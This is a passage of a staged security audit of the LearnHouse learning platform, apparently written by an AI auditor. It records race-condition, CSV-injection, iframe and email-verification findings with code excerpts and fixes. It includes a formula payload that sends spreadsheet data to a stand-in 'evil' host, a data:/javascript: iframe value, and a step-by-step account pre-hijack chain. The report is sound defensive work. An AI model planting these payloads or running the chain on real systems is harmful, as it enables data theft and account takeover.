**Observations (by-design / not scored):** (1) an `assignments.create` API token acting via `on_behalf_of_user_id` skips the deadline check and the post-submit answer-freeze that bind session students (`assignments.py:2180-2219, 2843`) — documented as intentional ("the custom frontend owns enrollment/deadline"); it still cannot set a grade. (2) `CourseUpdate.thumbnail_image`/`thumbnail_video`/`seo`/`extra_metadata` are free-string/dict mass-assignable via the `update_course` loop, but only by an UPDATE-capable caller and with no confirmed downstream traversal/XSS sink in scope — latent, flagged for the frontend (mirrors the F-47 podcast-`seo` note).

---

### Verified hardened this stage (so later stages don't re-chase)

Read and confirmed correct this session (channel-consistency + API lens): **join/signup** — `join_org` enforces the org's signup mode server-side (inviteOnly requires a valid code, self-only join, email-verified gate; `services/orgs/join.py`); **org config setters** (~25 `update_org_*_config`) all gate on `rbac_check(..., "update")` (the F-01 root cause, not new); **certifications** — CREATE/READ/UPDATE/DELETE via `check_resource_access`, completion checked server-side; **trail** — `add_activity_to_trail`/`add_course_to_trail` require course `READ` and pin everything to `user.id` (only F-12's `/start` had the gap); **media** — every op `check_resource_access`-gated, `MediaUpdate` limited to safe fields; **user lookups** (`/id`,`/uuid`,`/username`) return `UserReadPublic` (no email/`is_superadmin`), auth-required; **org member listing/export** require org **admin** (`services/orgs/users.py:143-149, 386-388`); **search** — per-type public/published/membership filters, `UserReadPublic` projection, API-token org+rights check, rate-limited; **analytics reads** — every dashboard double-gated `_verify_org_membership` + `_verify_org_admin` (only event-ingest F-46 is member-only); **webhooks** — every handler `require_org_admin`; **roles** — create enforces `roles.action_create`, update/delete **block `TYPE_GLOBAL` system roles** and cap escalation to the caller's own rights (frontend "system-role" heuristic is backed by a real server gate); **assignments** — deadline, max-retries (row-locked), no student self-grade / grade mass-assignment, answer-key/solution/hidden-test stripping (consistent across both task reads), and submission BOLA (own-only) all hold server-side; **discussions/communities** — comment edit (author-only) / delete (author or community-DELETE), discussion edit/delete (author or org-admin), and **vote/reaction manipulation** all correctly bind `user_id` to the acting principal with DB unique constraints (no body-`user_id`, no multi-vote); **mass-assignment** update models (`FolderUpdate`, `BoardUpdate`, `PlaygroundUpdate`, `ChapterUpdate`, `ActivityUpdate`, `UserUpdate`) expose no ownership/`org_id` fields — no cross-org relocation. The user/profile mass-assignment hardening claimed in stage-01 (`is_superadmin`/`id`/`email_verified`/`extra_metadata` protected) was re-verified true on all three write paths.

**Stage complete.**

---

## CVE pattern analysis

> Stage: **05 — CVE pattern matching (patterns AI misses)** (this session). Append-only; extends stages 00–04. Methodology: for each of the 10 real-world CVE pattern classes in the stage rubric I searched `targets/learnhouse/` for structurally-similar code (same assumption, same gap), traced the full path, and confirmed exploitability against the shipped controls. Three focused sub-audits located candidates for the higher-yield logic patterns (race/TOCTOU; mass-assignment + second-order injection; email-verification/account-linking); **every `file:line` recorded below was independently re-read and confirmed in source by this session** before it was written — no candidate was taken on faith. Patterns I could confirm directly (1, 2, 4, 7, 9, 10) were read end-to-end and are documented as "checked, no new finding" with exactly what was examined. New IDs continue from stage-04 (F-60). Deployment context unchanged: **single-tenant OSS** (`mode:"oss"`, `multi_org_enabled:false`, AI off) — findings whose runtime trigger needs SaaS/multi-tenant or AI are marked latent exactly as F-14/F-36/F-49 were.
>
> Net-new confirmed this stage: **F-61** (auth rate-limiter non-atomic check-then-increment), **F-62** (usage/seat quota check non-atomic with create — SaaS), **F-63** (`UserOrganization` missing unique constraint → duplicate-membership race), **F-64** (CSV formula injection via the un-guarded signup-field label/key in the org-users export **header**), **F-65** (stored embed `embedUrl` → `<iframe src>` with no render-time scheme check — latent), **F-66** (email-verification token bound to `user_uuid` but **not** the email + dead `invalidate_verification_tokens` → verify-an-address-you-don't-own / account pre-hijack), **F-67** (verify-email auto-sign-in skips the org allowed-login-method policy). Patterns 1, 2, 4, 5, 7, 9, 10 produced **no** new findings — the codebase is specifically hardened against each (notes below prove they were tested, not skipped).

---

### Pattern 1 — Password-reset / email-link poisoning via Host header — checked, no new finding

- **Studied:** GitLab CVE-2023-7028, Django CVE-2016-9014 (reset URL built from the request `Host`/`X-Forwarded-Host`).
- **What I read:** every email-link builder routes the base URL through `get_base_url_from_request` (`apps/api/src/services/email/utils.py:385-411`) → `get_trusted_base_url_from_request` (`:355-382`) → `_is_allowed_base_url` (`:91-155`). In **single-tenant** (this deployment) `_is_allowed_base_url` accepts a request Origin/Referer host **only** if `req_host in {configured domain, frontend_domain}` (`:105-108`); an un-allowed Origin/Referer is rejected and the code falls back to the configured `frontend_domain` (`:404-408`) *before* ever using the raw request host — the raw `request.url.netloc` fallback (`:411`) is reachable only when `frontend_domain` is unset. Password-reset (`services/users/password_reset.py:169,356`), email-verification (`services/users/email_verification.py:141-158`), invites, nudges and admin magic-links all use these validated helpers (grep of `request.base_url`/`request.url.netloc` shows only the two guarded fallbacks + `get_media_base_url` for logos). Cookie scope (`routers/auth.py:84-147`) returns host-only in single-tenant and, in multi-tenant, only ever *narrows* to host-only on a forged Origin/Referer/Host (never widens to the shared apex).
- **Conclusion:** the exact CVE-2023-7028 vector is defended by an origin allow-list + configured fallback. No new finding. (F-42 already covers the unrelated "reset code in the URL query string".)

### Pattern 2 — OAuth / SSO state confusion & redirect manipulation — checked, no new finding

- **Studied:** CVE-2023-2182 / CVE-2021-22205 (OAuth/SAML state, `redirect_uri` bypass, IdP-profile-driven SSRF).
- **What I read:** the Google token flow (`routers/auth.py:646-894` → `services/auth/utils.py:124-260` `signWithGoogle`) **audience-verifies** the access token (`_verify_google_token_audience`, confused-deputy guard, `utils.py:106-108`), resolves identity **only** from Google's returned `email` with an explicit-`email_verified` check that accepts boolean `True` or string `"true"` (defeating the `"false"`-string trick), and **ignores the attacker-supplied `body.email`** for identity (`utils.py:135-172`); the invite-only branch re-derives the invite email from the Google-verified address (`routers/auth.py:705-723`). The frontend callback validates `state` (`apps/web/app/auth/callback/google/page.tsx:37-39,103-108`) and the `returnOrigin` bounce is restricted to a platform host **or** a backend-verified registered custom domain (`:63-98`) — an `attacker.com` `returnOrigin` is rejected, so the OAuth code is never leaked cross-origin. SAML/other IdPs are EE (absent).
- **Conclusion:** state is checked, `redirect_uri`/returnOrigin is allow-listed, and the token is audience-bound. No new finding. (F-31/F-43 remain the residual low-severity redirect items.)

### Pattern 3 — Race conditions in auth state transitions — NEW: F-61, F-62, F-63

- **Studied:** TOCTOU permission-check CVEs (Pattern-3 family). The codebase is *mostly* careful about atomicity — refresh-token rotation (`security/auth.py:352` `SET nx`), MFA TOTP (`services/auth/mfa.py:142` conditional `UPDATE ... RETURNING`), backup codes (`mfa.py:252` `UPDATE ... WHERE used_at IS NULL RETURNING`), magic-link jti burn (`services/auth/magic_login.py:65` `SET nx`, fails closed), assignment max-retries (`services/courses/activities/assignments.py:3565` `with_for_update`), certificate/trail issuance (unique constraints), account lockout (`services/security/account_lockout.py:127` single atomic `UPDATE`), AI-credit reserve and invite-creation (Lua `check-and-write`) are all atomic and were re-confirmed this stage. The three gaps below are where that discipline is missing.

#### F-61 — [Low/Med] Auth rate limiter is a non-atomic check-then-increment (concurrency admits an oversized burst past every limit built on it)

- **Inspired by:** TOCTOU permission-check / rate-limit-bypass CVEs (Pattern 3).
- **Location:** `apps/api/src/services/security/rate_limiting.py:113-136`
  ```python
  current_count = r.get(rate_limit_key)          # 114  round-trip 1 (READ)
  ...
  if current_count >= max_attempts:              # 124  decision on the stale READ
      return False, ...
  new_count = r.incr(rate_limit_key)             # 132  round-trip 2 (WRITE)
  ```
- **Root cause:** the limit *decision* (`:124`) is made from a GET that is a separate Redis round-trip from the INCR (`:132`). Redis serialises each command, but each client does GET → evaluate-in-Python → INCR, so concurrent requests all observe `current_count < max_attempts` before any INCR lands and are all admitted — the classic check-then-act window. The first burst against a cold/low key admits roughly `max_attempts + peak_concurrency` requests in the window; afterwards the counter is over the ceiling and later requests block (one oversized burst per window per key). The same file already has the correct atomic pattern available elsewhere (`reserve_ai_credit` Lua, `_LUA_ATOMIC_INVITE`) — it just isn't applied here, nor in `increment_rate_limit` (`:517`) or `check_invite_rate_limit` (`:335,353-361`).
- **Exploitability:** CONFIRMED by code inspection. Backs `check_login_rate_limit` (30/5min, `:139`; used by `routers/auth.py:496` login and `:930` magic-link request), `check_signup_rate_limit`, `check_api_token_rate_limit`, `check_invite_acceptance_rate_limit`, `check_admin_user_provision_rate_limit`, `check_ai_rate_limit`, and refresh. Unauthenticated for the login/signup/magic-link limits.
- **Impact:** credential-brute-force / signup / token-mint / AI-cost amplification — a concurrent burst defeats the *per-window* ceiling once per window. Bounded (not unlimited): after the burst the limit re-engages, Argon2 slows each login guess, and account-lockout (atomic) still fires across ≥2 IPs on the correct-password path. Severity Low/Med. **Relationship:** for the *login* limit specifically, **F-05** (XFF spoofing) already provides a *complete* per-IP bypass in the shipped nginx config, so F-61 adds little there; F-61's independent value is (a) it bypasses limits keyed on non-IP identities and (b) it survives an F-05 fix. Distinct from F-16 (lockout only on the correct-password path).
- **Already reported in prior stages?:** no — new finding (distinct root cause from F-05/F-16).
- **Remediation:** make the counter atomic — `INCR` first then compare (`new = r.incr(key); if new == 1: r.expire(key, window); allowed = new <= max`), or a small Lua `INCR`+`EXPIRE`+compare, mirroring `_LUA_ATOMIC_INVITE`.

#### F-62 — [Low, SaaS-only] Usage/seat quota check is not atomic with the create step (concurrent requests exceed a plan cap)

- **Inspired by:** TOCTOU quota-bypass CVEs (Pattern 3).
- **Location:** `apps/api/src/security/features_utils/usage.py:290-332` `check_limits_with_usage` — counts live rows then returns; the caller does the INSERT + `increase_feature_usage` as **separate later steps**:
  ```python
  current_usage = await _get_actual_usage(feature, org_id, db_session)   # 326  SELECT count(*)
  if current_usage >= feature_limit:                                     # 328  decision
      ... return True                                                    #      (create happens in the caller)
  ```
  No row lock, no unique constraint, no atomic reserve. Call sites where check and create are far apart: members — `services/orgs/join.py:46`→INSERT `:119/:158`, `services/auth/utils.py:267`→`:275`, `services/admin/admin.py:1082`→`:1116/:1176`; courses — `services/courses/courses.py:614`→`:695`; **admin seats** — `check_admin_seat_limit` (`usage.py:798-799`) and `enforce_admin_seat_limit_for_role_change` (`usage.py:878`) count seats then the role INSERT/UPDATE happens separately (`admin.py:1087/1116`, `services/orgs/users.py:832/835`).
- **Exploitability:** concurrent requests all read `current_usage < limit` and all create → free-plan org exceeds its member/course/usergroup/podcast/assignment/admin-seat cap. `_is_non_saas()` short-circuits the whole check, and non-free plans deliberately allow overage (`usage.py:330-331`), so it only bites a **free-plan org in SaaS/multi-tenant** mode — **latent in this OSS single-tenant deployment**. Contrast: the codebase *did* add unique constraints to `TrailRun`/`TrailStep`/`CertificateUser`, just not to the quota paths.
- **Impact:** plan/billing-limit bypass (incl. exceeding the admin-seat cap); not privilege escalation. Severity Low.
- **Already reported in prior stages?:** no — new finding.
- **Remediation:** enforce caps with a DB unique/partial constraint or a `SELECT ... FOR UPDATE` over the count in the same transaction as the INSERT, or an atomic Redis reserve like `reserve_ai_credit`.

#### F-63 — [Low] `UserOrganization` has no unique constraint → concurrent joins create duplicate memberships (F-12/F-17 family)

- **Inspired by:** SELECT-then-INSERT-without-unique-constraint TOCTOU (Pattern 3; same shape as GitHub Rails mass-assignment-era duplicate bugs).
- **Location:** `apps/api/src/db/user_organizations.py:6-20` — only plain indexes (`ix_userorg_user_org`, `ix_userorg_org_role`), **no `UniqueConstraint("user_id","org_id")`**. Every member-add path is "check-existing-then-INSERT": `services/orgs/join.py:86-94`→INSERT `:111/:150`, `services/auth/utils.py:259-275` (Google existing-user join), `services/admin/admin.py:1097-1116`.
- **Exploitability:** two concurrent self-joins by the same user (or concurrent OAuth + form join) both pass the existence check and both INSERT → duplicate membership rows. All self-service paths hard-code `role_id=4`, so it grants no elevated role; removal paths delete `.all()` matching rows, so no persist-after-removal.
- **Impact:** data-integrity / member-count inflation (`_get_actual_member_count` counts rows, feeding F-62) and could perturb the `len(admins)` last-admin guard (`services/orgs/users.py:800-816`). Severity Low; overlaps the F-12/F-17 missing-unique-constraint family (distinct table).
- **Already reported in prior stages?:** no — new finding; same **class** as F-12 (trail) and F-17 (User.email).
- **Remediation:** add `UniqueConstraint("user_id","org_id")` on `UserOrganization` (as done for trail/certificate tables) and handle the IntegrityError as "already a member".

### Pattern 4 — Path normalization mismatches between components — checked, no new finding

- **Studied:** CVE-2021-41773/42013 (Apache), nginx alias traversal, double-encoding / NUL-truncation mismatches.
- **What I read:** nginx (`docker/nginx.conf`) uses standard **prefix** `location` blocks with default URI normalisation, proxying the normalised path to FastAPI/Next.js — no `alias`, no rewrite that could desync from the app router. Content serving normalises defensively **before** the filesystem join: `_validate_content_path` (`routers/content_files.py:121-142`) double-`unquote`s (catches `%252e`), rejects `..`/leading-`/`/NUL, then `os.path.realpath` + `startswith(base + os.sep)` containment; `local_content.py`, `stream.py` (`_safe_hls_relpath`) and `upload_content._safe_content_path` do the same (re-confirmed as the "Controls verified present" note states). `Content-Disposition` filenames are RFC-5987 `quote(..., safe='')`-encoded (`content_files.py:118`). The Next.js middleware (`apps/web/proxy.ts`) does **routing/rewriting only** — authorization is enforced server-side by FastAPI on each API call, so a middleware path quirk cannot bypass data access.
- **Conclusion:** the two-parser mismatch the CVEs exploit does not exist here; traversal is closed at the app boundary. No new finding. (F-23 already notes internal routes reachable through nginx; F-25 the SCORM-extension allow-list gap.)

### Pattern 5 — Mass assignment / parameter binding in non-obvious places — checked, no new finding

- **Studied:** CVE-2012-5664 (Rails mass assignment) and the modern variants (nested params, bulk/CSV import column mapping, webhook payloads updating models).
- **What I read:** course **import** (`services/courses/transfer/import_service.py:613-631`) and **LMS migration** (`migration/migration_service.py:373-664`) build models field-by-field — `org_id`/author `user_id`/UUIDs/dates are set server-side and `published`/`public` come from the importer's own `ImportOptions`, not the package (no `Model(**package_data)`); create paths (`create_course:602-623`, `create_assignment:1130-1144`) override the sensitive keys after `model_dump`. All `setattr`/`vars()` update loops use narrow `*Update` models exposing no `org_id`/`id`/ownership (re-verified `CertificationUpdate`, `OrganizationUpdate`, `RoleUpdate`, `PodcastEpisodeUpdate`, `MediaUpdate`; corroborates the stage-04 "Verified hardened" list). There is **no inbound webhook / Resend / `/internal/emails` consumer that mass-assigns from a payload** — inbound internal endpoints are key-gated and non-mass-assigning (board ydoc = binary blob; `update_org_plan` sets only the validated `plan` key). Org config cannot be self-escalated: `plan`/`overrides`/security toggles are not writable through the field-specific `update_org_*_config` routes, and `update_org` only touches `Organization` model fields. There is no GraphQL.
- **Conclusion:** binding is allow-list-based everywhere it matters. No new finding (existing mass-assignment items F-12/F-54/F-58 stand).

### Pattern 6 — Second-order injection via stored data — NEW: F-64, F-65

- **Studied:** stored-then-differently-rendered CVEs (blind/stored SQLi, CSV formula injection, stored XSS via a value safe in its first context). Most sinks here are guarded — email/notification builders `html.escape` every interpolated value (`services/users/emails.py:556-733,844-901`, `services/auth/magic_login.py:128-130`); `Content-Disposition` uses server-generated names or RFC-5987 encoding; the analytics enrichment "second query" is parameterised (`services/analytics/enrichment.py:37-61`); JSON-LD escapes `<>&` (`apps/web/components/SEO/JsonLd.tsx`). The two gaps below are where a value stored safely in one context is later consumed unsafely in another.

#### F-64 — [Low/Med] CSV formula injection via the signup-field label/key written **raw into the org-users export header** (gap in the `_csv_safe` coverage)

- **Inspired by:** CSV/formula-injection CVEs (stored value evaluated later by a spreadsheet app) — Pattern 6.
- **Location:** `apps/api/src/services/orgs/users.py:453-460` (`export_organization_users_csv`)
  ```python
  writer.writerow(
      ["Name","Username","Email","Groups","Role","Joined","Email Verified","Signup Method","Last Login"]
      + [f.label or f.key for f in custom_fields]      # 459  header written RAW — not _csv_safe()'d
  )
  ```
  Every **data** cell in the same function *is* guarded (`:518,521-528`, e.g. `_csv_safe(user.username or "")`), and the guard (`users.py:48-58`) prefixes a leading `= + - @ \t \r` with `'` — but the **header** row is not passed through it. The comment at `:507-508` even names the formula-injection risk while applying the guard only to data.
- **Root cause / store context:** the custom-field `label`/`key` is attacker-set via `PUT /orgs/{org_id}/config/signup-fields` → `update_org_signup_fields_config` (`services/orgs/orgs.py:1719-1787`, gated by org **"update"**), where `SignupFieldItem.key`/`label` are unrestricted `str` (`db/organization_config.py:280-281`) — stored and re-served verbatim (`services/orgs/signup_fields.py:35-68`). A label of `=HYPERLINK("http://evil/?x="&A1)`, `@SUM(...)`, or a legacy `=cmd|...` DDE string is stored intact.
- **Exploitability / privilege crossing:** CONFIRMED (guard demonstrably absent on the header path; exploitation is standard spreadsheet behavior). Write requires org-update (admin/maintainer tier); the **export** (`routers/orgs/orgs.py:165-197` → `services/orgs/users.py:383-391`) is reachable by an org admin/maintainer **or a platform superadmin** exporting any org — so a lower-trust maintainer can plant a payload that fires on platform-staff machines when they open the file.
- **Impact:** data exfiltration (`=HYPERLINK`/`WEBSERVICE`) or legacy DDE command execution on the machine of whoever opens the CSV. Severity Low/Med (needs a formula-evaluating spreadsheet app + an admin-tier planter). Distinct code path from the already-guarded analytics/audit exports.
- **Already reported in prior stages?:** no — new finding (the stage-01/04 notes credit `_csv_safe` on analytics/audit + the org-export *data* rows; this is the org-export *header*).
- **Remediation:** wrap the header cells in `_csv_safe` too (`[_csv_safe(f.label or f.key) for f in custom_fields]`), or restrict signup-field `key`/`label` to a safe charset at write time.

#### F-65 — [Low, latent] Stored embed `embedUrl` rendered into `<iframe src>` with no render-time scheme validation (sibling of F-34)

- **Inspired by:** second-order / stored-value-in-a-new-sink (Pattern 6); same family as F-34 (`javascript:` in a profile-link `href`) but a different sink.
- **Location:** `apps/web/components/Objects/Editor/Extensions/EmbedObjects/EmbedObjectsComponent.tsx:91-100`
  ```tsx
  const processedUrl = isYoutubeUrl ? getYouTubeEmbedUrl(embedUrl) : embedUrl;  // 91 stored value, unmodified
  return <iframe src={processedUrl} ... />;                                     // 94-99
  ```
- **Root cause:** scheme validation exists only in the authoring-time handler `handleUrlChange` (`:214-242`, rewrites non-`http(s)` → `https`) — it does **not** run when block content is written directly through the content API (block `content`/`details` is a free-form JSON dict, not scheme-validated server-side). So `embedUrl: "data:text/html,<script>…"` (or `javascript:…`) reaches the iframe `src` unfiltered. (The embed *code* path is safe — `sanitizedEmbedCode` is DOMPurify-sanitised at render, `:103-104,201-212`.)
- **Exploitability:** stored by a course author/**contributor** (course UPDATE; cf. F-54), rendered to every learner who opens the activity. **Browser-dependent:** modern Chrome/Firefox block `javascript:` iframe navigation (latent there); a `data:` iframe renders in an **opaque** origin — so it cannot read LearnHouse cookies/tokens (unlike F-34's same-origin `href`), bounding impact to content-injection/phishing inside the LearnHouse chrome. Needs a browser to confirm which scheme still fires → NEEDS_MANUAL.
- **Impact:** latent stored content-injection (phishing / opaque-origin script) via a course activity. Severity Low.
- **Already reported in prior stages?:** no — new finding; distinct sink from F-34 (same `safeHref`-style gap, different component). Related latent note: course/podcast `seo` dicts copied verbatim on import (F-47 family).
- **Remediation:** re-validate `embedUrl`'s scheme (allow only `http`/`https`) at render time in `EmbedObjectsComponent`, and reject non-`http(s)` `embedUrl` server-side on block write.

### Pattern 7 — Deserialization gadget chains in unexpected formats — checked, no new finding

- **Studied:** CVE-2015-8562 / CVE-2019-18935 / Log4Shell (deserialization hidden in sessions, caches, YAML, XML, logging).
- **What I read:** no `pickle`/`cPickle`/`marshal`/`yaml.load`/`jsonpickle`/`eval`/`exec` on request data anywhere in `apps/api/src` (grep clean). Sessions are **stateless JWTs** (HS256 pinned, `algorithms=[ALGORITHM]`, `security/auth.py:122-125` — no alg-confusion), not serialized server-side objects. Redis is used only for JSON blobs and integer counters (`json.dumps`/`json.loads`), never a Python-object codec; the one `r.eval(...)` (`services/orgs/invites.py:162`) is a **Redis Lua** script whose `KEYS[1]` glob is built solely from the server-generated `org.org_uuid` (`:165`), so no glob/gadget injection. No XML parsing of user input (grep for `etree`/`lxml`/`minidom`/`xmltodict` clean → **no XXE**); course packages are JSON+ZIP (extraction is F-25/zip-slip-guarded), not object graphs. Cache-poisoning of `org_cache:config:*` is not attacker-reachable (only authenticated writers set it; Redis is network-isolated).
- **Conclusion:** the deserialization surface the CVEs exploit is absent. No new finding.

### Pattern 8 — Privilege escalation via email verification / account linking — NEW: F-66, F-67

- **Studied:** GitLab CVE-2023-7028 ("verify / attach an email you don't own", token not bound to the specific email). I read the token generation-vs-consumption of every flow: password-reset codes are bound to `user_uuid`+`org` (`services/users/password_reset.py:153,275,349,423`); user/admin magic-links are `sub=email`+`purpose`+single-use `jti` (`services/auth/magic_login.py`, `services/admin/admin.py:1349-1449`); the JWT `type`/`purpose` gate refuses single-use tokens as sessions and vice-versa (`security/auth.py:604-638`); the nudge unsubscribe HMAC is recipient-bound + category-namespaced + constant-time; the Google existing-user link matches only Google-verified emails — **all confirmed correctly bound.** The email-verification flow is the one that isn't.

#### F-66 — [Medium] Email-verification token is bound to `user_uuid` but **not** the email, and `invalidate_verification_tokens` is never called → verify an address you don't own (account pre-hijack)

- **Inspired by:** GitLab **CVE-2023-7028** (verify/own an email you don't control because the token isn't bound to the specific address).
- **Location:**
  - Generation records the address but keys only on the uuid — `apps/api/src/services/users/email_verification.py:113-124`:
    ```python
    verification_data = {..., "user_uuid": user.user_uuid, "org_uuid": org_uuid, "email": user.email, ...}
    redis_key = f"email_verification:{user.user_uuid}:org:{org_uuid}:token:{token}"   # 123
    ```
  - Consumption verifies by uuid and **never compares the stored `email` to the row's current email** — `email_verification.py:204-253`:
    ```python
    redis_key = f"email_verification:{user_uuid}:org:{org_uuid}:token:{token}"   # 204 (all 3 from POST body)
    ...
    if verification_data["user_uuid"] != user_uuid: raise ...   # 225 redundant (uuid is in the key)
    user = (... where User.user_uuid == user_uuid ...)          # 232 lookup by uuid ONLY
    user.email_verified = True                                  # 248 marks the row's CURRENT email verified
    ```
    (`verification_data["email"]` is loaded but never checked — the router comment even states *"email is not used by verify_email_token at all"*, `routers/auth.py:1142`.)
  - The purge that would close it is **dead code:** `invalidate_verification_tokens` (`email_verification.py:319-335`, docstring *"Called when user changes email…"*) has **zero** production callers (grep: only its own def + tests).
  - Self-service email change resets the flag but does **not** purge tokens — `services/users/users.py:582-593`: on `email != user.email` it sets `email_verified=False`/`email_verified_at=None` (and `email_verified` is in `_PROTECTED_FIELDS`) but calls no invalidate; `resend_verification_email` (`email_verification.py:275-316`) mints additional concurrent tokens without invalidating earlier ones.
- **Root cause:** the token's only real binding is `user_uuid` (via the Redis key), not the email it was minted for; a live token therefore verifies whatever address the row *currently* holds.
- **Exploitability (CONFIRMED by code path; SaaS-gated):** `email_verified` is the SaaS login gate (`routers/auth.py:556,954`) and the public verify-email endpoint auto-issues a session on success (`:1156-1192`). Chain: (1) register `attacker@evil.com` → token **T1**; (2) `POST /auth/resend-verification` → token **T2** (both live under the attacker's uuid); (3) consume **T1** → verified + logged in; (4) `PUT /users/{id}` set `email = victim@corp.com` — must be **unregistered** (the conflict check at `users.py:553-558` blocks already-registered addresses) → `email_verified=False`, but **T2 stays live**; (5) `POST /auth/verify-email {token:T2, user_uuid:attacker_uuid, org_uuid}` → the row (now `victim@corp.com`) is marked verified and auto-signed-in. In **OSS mode** (this deployment) `email_verified` is not a login gate (accounts auto-verify, `users.py:209-210`), so the login-as-victim half is latent — but the pre-claimed row still enables the classic **pre-hijack via SSO merge**: `signWithGoogle` matches the pre-existing row by email (`services/auth/utils.py:170-172`), so when the org later onboards the real `victim@corp.com` via Google they are merged into the attacker-controlled account.
- **Impact:** verified-identity spoofing / account **pre-hijacking** of an unregistered address, escalating to full account takeover when the victim later signs in via SSO. Directly contradicts the "email verification (bound tokens)" hardening claim (the token is uuid-bound, not email-bound). Severity Medium (multi-step; primary login-as-victim impact is SaaS-gated; target must be unregistered). Distinct from F-02 (admin API email-swap of *others*, no `email_verified` reset) and F-52 (Maintainer email-swap) — this is the *self-service, own-account* path defeating its own re-verification control.
- **Already reported in prior stages?:** no — new finding.
- **Remediation:** in `verify_email_token`, require `verification_data["email"] == user.email` before setting the flag (bind the token to the address, not just the uuid); actually call `invalidate_verification_tokens(user_uuid, org_uuid)` from `update_user` (and password change), and have `resend_verification_email` invalidate prior tokens first — the function already exists.

#### F-67 — [Low] verify-email auto-sign-in skips the org allowed-login-method policy

- **Inspired by:** account-linking / verification session-issuance gaps (Pattern 8).
- **Location:** `apps/api/src/routers/auth.py:1179-1192` — `api_verify_email` mints a full session (`issue_session_or_challenge` + `set_auth_cookies`, `amr=AUTH_METHOD_MAGIC_LOGIN`) after a successful verification but **does not call `enforce_login_auth_method`**, unlike every other session-minting path (login `:573`, OAuth `:696`, magic-link verify `:1015`, signup `routers/users.py:174`). The comment at `:1169-1171` acknowledges stamping provenance "so a freshly-verified member could be matched against the org's allowed-method policy" — but the actual policy check is absent.
- **Exploitability:** an org that disabled password + magic-login (e.g. SSO-only) can still have a session minted through the verification endpoint by any user who verifies their own address. Not takeover (the user verified their own email), but an auth-method-policy bypass; it also completes step 5 of F-66 even in such orgs.
- **Impact:** org allowed-auth-method policy bypass on the verify-email auto-sign-in. Severity Low.
- **Already reported in prior stages?:** no — new finding.
- **Remediation:** call `enforce_login_auth_method(db_session, verified_org.id, AUTH_METHOD_MAGIC_LOGIN)` before issuing the session in `api_verify_email` (or omit the auto-sign-in and require an explicit login).

### Pattern 9 — SSRF via PDF/document generation or link preview — checked, no new finding

- **Studied:** wkhtmltopdf/ImageMagick/link-unfurl SSRF, DOCX/XLSX XXE, `file://`/IMDS fetches.
- **What I read:** the shared `ssrf_guard` (`services/utils/ssrf_guard.py`) is exemplary — `resolve_and_validate_url` blocks `0.0.0.0/8`, `10/8`, `100.64/10`, `127/8`, **`169.254/16` (IMDS/link-local)**, `172.16/12`, `192.168/16`, IPv4-mapped IPv6, `::1`, `fc00::/7`, `fe80::/10`, plus `localhost`/`metadata.google.internal`, and `assert_connected_peer_allowed` re-checks the actual TCP peer (DNS-rebinding close). It guards **link preview** (`services/utils/link_preview.py:76-147` — `follow_redirects=False`, per-hop re-validation, byte cap, content-type gate), **webhooks** (`dispatch.py`) and **custom-domain** verification. There is **no server-side PDF/HTML-to-PDF generation** (no weasyprint/wkhtmltopdf/puppeteer/prince/mPDF — only `pypdf` *reads* text for RAG, AI-off), **no XML/DOCX entity expansion** (no XML parser on user input), and no import-from-URL that bypasses the guard. Certificates are frontend-rendered (no server render sink).
- **Conclusion:** the guard covers exactly the ranges these CVEs abuse. No new finding. The one residual SSRF-ish item is **F-10** (Next.js `/_next/image` `remotePatterns:**`), which bypasses this *Python* guard entirely and is already reported.

### Pattern 10 — Auth bypass via HTTP method / verb tampering — checked, no new finding

- **Studied:** `@Secured`-on-GET-only, `HEAD`/`OPTIONS`/`X-HTTP-Method-Override` bypasses.
- **What I read:** there is **no method-override support** (no `X-HTTP-Method-Override`/`_method` handling anywhere; FastAPI has none by default) and only `SelectiveGZipMiddleware` + CORS are registered (`apps/api/app.py:154-155`; EE middlewares absent). FastAPI/Starlette bind auth via per-route dependencies, and **router-level `dependencies=[...]` (in `router.py`) apply to every method of the router** — so authz cannot differ by verb on the same path; auto-generated `HEAD` runs the same dependency chain as its `GET`. `OPTIONS` is answered by CORSMiddleware (pinned in single-tenant) before route logic and leaks nothing. CSRF relies on `SameSite=Lax; Secure` cookies (F-19), which method tampering does not defeat.
- **Conclusion:** the per-method/verb inconsistency these CVEs need does not exist in this dependency-based design. No new finding.

---

### Controls corroborated hardened this stage (so later stages don't re-chase)

Re-read and confirmed correct this session while applying the CVE-pattern lenses: **email-link/base-URL** origin allow-list + configured fallback (Pattern 1); **Google OAuth** audience + verified-email binding and frontend `state`/`returnOrigin` allow-listing (Pattern 2); **atomic** refresh-rotation, MFA TOTP, backup-code consume, magic-link jti burn, assignment `with_for_update`, account-lockout, AI-credit + invite-creation Lua (Pattern 3 — only F-61/62/63 were the exceptions); **content-path traversal** double-decode + realpath containment and `Content-Disposition` RFC-5987 encoding (Pattern 4); **allow-list binding** on course import/migration, all `*Update` models, and the absence of any inbound mass-assigning webhook (Pattern 5); **`html.escape`** on all email builders, parameterised second-order analytics SQL, JSON-LD escaping (Pattern 6 — only F-64/65 were the exceptions); **stateless HS256 JWT** with no `pickle`/`yaml`/XXE surface (Pattern 7); **email-bound/single-use** password-reset codes, magic-links, JWT type/purpose gate, unsubscribe HMAC, Svix-verified Resend inbound (Pattern 8 — only F-66/67 were the exceptions); the **`ssrf_guard`** IMDS/private-range blocklist + DNS-rebinding peer check (Pattern 9); **per-router dependency** auth with no verb-override surface (Pattern 10).

**Stage complete.**

---

## Writeup-inspired findings

> Stage: **06 — Vulnerability reproduction from real-world writeups** (this session). Append-only; extends stages 00–05. Methodology: for each of the 12 bug-bounty/CVE techniques in the stage rubric I (a) confirmed whether the target has the technique's *exact* preconditions (same framework behavior, same endpoint type, same data flow), (b) traced the real code to judge whether the specific mechanic works, and (c) either referenced the prior-stage finding it maps to or documented a new one. Four background sub-audits fed this stage (use-once/redemption races; markdown/HTML render sinks; identifier/slug/token generation; setup/default-config/secret exposure); **every `file:line` recorded below was independently re-read in source by this session before it was written.** New IDs continue from stage-05 (F-67). Deployment context unchanged: **single-tenant OSS** (`mode:"oss"`, `multi_org_enabled:false`, AI off, Judge0/Tinybird/HLS/custom-domains/nudges/demo off) — findings whose trigger needs the CLI setup path, SaaS/multi-tenant, or a disabled integration are marked latent exactly as F-05/F-14/F-23/F-44 were.
>
